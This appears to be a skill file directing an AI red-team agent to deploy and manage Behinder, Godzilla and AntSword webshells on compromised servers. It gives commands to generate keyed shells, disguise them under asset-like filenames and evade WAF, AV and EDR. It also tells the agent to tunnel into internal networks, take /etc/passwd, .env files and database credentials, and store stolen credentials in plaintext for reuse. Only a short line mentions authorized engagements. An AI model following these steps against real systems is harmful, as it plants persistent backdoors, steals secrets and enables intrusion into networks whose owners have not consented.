---
name: webshell-toolkit
description: How to launch and use Behinder / Godzilla / AntSword to upload and manage WebShells, keep access, and operate the target server
whenToUse: You already have an upload point/file write/command execution and need to land and operate a WebShell
role: exploit
enabled: true
---

# WebShell Toolkit (already in place)

Directory `$DSH_HOME/redteam/toolkit/`; Java 25 is installed.

## Iron Rule: What You Land Must Be a Behinder or Godzilla Shell (an encrypted shell)

**The user will connect to this entry point directly from the console with the Behinder/Godzilla client**, therefore:
- **By default land only an encrypted Behinder or Godzilla shell**, and record `shell_type` + `pass_key` in the store (`redteam_webshell_add`).
- **A one-liner shell (`?cmd=`), a hand-rolled shell or an in-memory shell is not a deliverable**: the user cannot connect to it and cannot operate it interactively. It is only a **temporary relay** (for example, solely to deliver the real shell or to build a tunnel), and the note must say "temporary relay, not a delivered entry point".
- Generating a Godzilla shell in the GUI needs a person present; **prefer "generating a Behinder shell without the GUI" below** — one command produces a deliverable shell.

## Generating a Behinder Shell Without the GUI (recommended, scriptable)

A Behinder shell is just a template with the key written in: key = `md5(connection password)[:16]`. The repo ships templates:
`$DSH_HOME/redteam/toolkit/Behinder/server/{shell.jsp,shell.jspx,shell_java9.jsp,shell.php,shell.aspx,shell.ashx,shell.asp}`

```bash
TK=$DSH_HOME/redteam/toolkit
PASS='Rt@2026#xz'                       # connection password (generate it randomly, do not use rebeyond)
KEY=$(printf '%s' "$PASS" | md5sum | cut -c1-16)   # Behinder wants the first 16 characters of the 32-character md5
# JSP: replace the key in the template
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.jsp > /tmp/rt-shell.jsp
# PHP: same idea (the template variable is $key)
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.php > /tmp/rt-shell.php
echo "connection password $PASS | key $KEY"      # both must go into runs/ and redteam_webshell_add
```

- The default key `e45e329feb5d925b` = `md5("rebeyond")[:16]` (that is what the comment in the template means) — **you must replace it with your own password**; using the default password is handing the shell to the defenders.
- When the target has a WAF/AV signature, use the unicode-escaped variant `shell_uni.jsp`: the key is escaped too, so replace it character by character as `\\u00xx` (python can generate it).
- Verified: all seven templates `shell.jsp / shell.jspx / shell_java9.jsp / shell.php / shell.aspx / shell.ashx / shell.asp` accept the key change with the single `sed` command above.

Godzilla shell (when you need the GUI):
```bash
DISPLAY=:10.0 java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar
# Manage -> Generate: payload java/jsp, encrypter Java_AES_BASE64, random password and key -> upload it once generated
```

## After Uploading You Must Verify "the User Can Connect"
1. `curl -s -o /dev/null -w '%{http_code}' "https://target/upload/x.jsp"` → expect 200 (**do not test with a GET carrying a cmd parameter** — Behinder/Godzilla shells do not answer plaintext commands).
2. Open a new connection in the Behinder or Godzilla GUI (URL + connection password) and click "Test connection" → it only counts once it connects; then run `id/whoami` in the virtual terminal.
3. The store record must be complete: `url`, `shell_type=behinder|godzilla`, `pass_key=connection password`, `privilege`, `secret_ref` (evidence file); then **immediately build a suo5 tunnel** (skill `suo5-tunnel`).

## Tool Overview

| Tool | Launch command | Notes |
|---|---|---|
| Behinder v4.1 | `java -jar $DSH_HOME/redteam/toolkit/Behinder/Behinder.jar` | AES-encrypted traffic, JSP/PHP/ASPX |
| Godzilla v4.0.1 | `java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar` | Fully encrypted payloads for JSP/PHP/ASPX |
| AntSword | `$DSH_HOME/redteam/toolkit/AntSword/AntSword-Loader-v4.0.3-linux-x64/AntSword` | On first launch pick the source directory `antSword-2.1.16` |
| suo5 tunnel | `./suo5-linux-amd64` | See the `suo5-tunnel` skill |

## Typical Workflow (authorized engagement)
1. **Find a write point**: upload vulnerability / arbitrary file write / admin-panel plugin upload / template write / database file write (`INTO OUTFILE`).
2. **Generate the payload**: pick JSP/JSPX/PHP/ASPX for the target's language (see "Generating a Behinder shell without the GUI" above); generate the password randomly and note it in `runs/`.
3. **Upload and access it**: `curl -s "https://target.example.com/upload/x.jsp"` and confirm a 200; do not leave the shell on an obvious path (such as `/shell.jsp`) — use a random filename in the same style as the static assets.
4. **Manage the connection**: add the URL + password in the tool, test the connection; once it works, run commands in the virtual terminal.
5. **Maintain and exploit**:
   - Collect `id/whoami/hostname/uname -a`, system accounts, internal IPs, routes.
   - **Immediately build a suo5 tunnel into the internal network** (skill `suo5-tunnel` — this is the standard channel for breaking into an internal network).
   - Grab sensitive files: `/etc/passwd`, configs, `.env`, source code, database connection strings → store them in `runs/`.
6. **Record to the store**:
   - `redteam_webshell_add` (url / **shell_type** / **pass_key** / privilege / secret_ref)
   - `redteam_access_add` (host/account/method webshell/privilege/session reference)
   - `redteam_vuln_update` to set the entry vulnerability to `exploited`
   - `redteam_http_evidence_add` to keep the upload request and the shell access request
   - `redteam_chain_add` (stage=exploit/access)

## Command Execution (only for temporary relay)
If you only need a one-shot command execution, use the existing RCE or tunnel directly — there is no need to drop a one-liner shell:
```bash
# example: pass a parameter through a temporary one-liner shell (delete it after use; it is not a delivered entry point)
curl -s "https://target.example.com/upload/x.jsp?cmd=id"
# Behinder/Godzilla are GUI tools; from a command line a suo5 tunnel plus ordinary tools is less work
```

## Caveats
- A generated shell may only be uploaded to **the target of this authorized engagement**; clean up afterwards as needed (delete the file, restore the original state).
- The tool GUIs need a graphical session (`DISPLAY=:10.0` works).
- Record credentials with `redteam_credential_add`: **plaintext in `secret_value`** (the panel shows it directly, ready for reuse), and also write the evidence file under `runs/` and reference it in `secret_ref`. The asset library stays on this machine — do not carry the library or exports out with you.
- The target may have EDR/AV: test whether the shell survives first, so repeated drops do not raise alerts; if a drop fails, switch language/encoding (JSP→JSPX→PHP) or switch upload point.
